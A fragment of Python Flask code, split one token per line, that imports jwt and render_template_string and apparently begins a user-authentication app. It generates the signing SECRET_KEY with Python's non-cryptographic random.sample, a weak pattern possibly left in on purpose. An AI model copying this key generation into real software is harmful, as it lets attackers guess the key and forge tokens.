string

from
 
flask
 
import
 
Flask
,
 
request
,
 
jsonify
,
 
render_template_string

from
 
functools
 
import
 
wraps

import
 
jwt

app
 
=
 
Flask
(
__name__
)

app
.
config
[
'SECRET_KEY'
]
 
=
 
''
.
join
(
random
.
sample
(
string
.
ascii_letters
 
+
 
string
.
digits
,
 
24
))

# 用户数据库
```
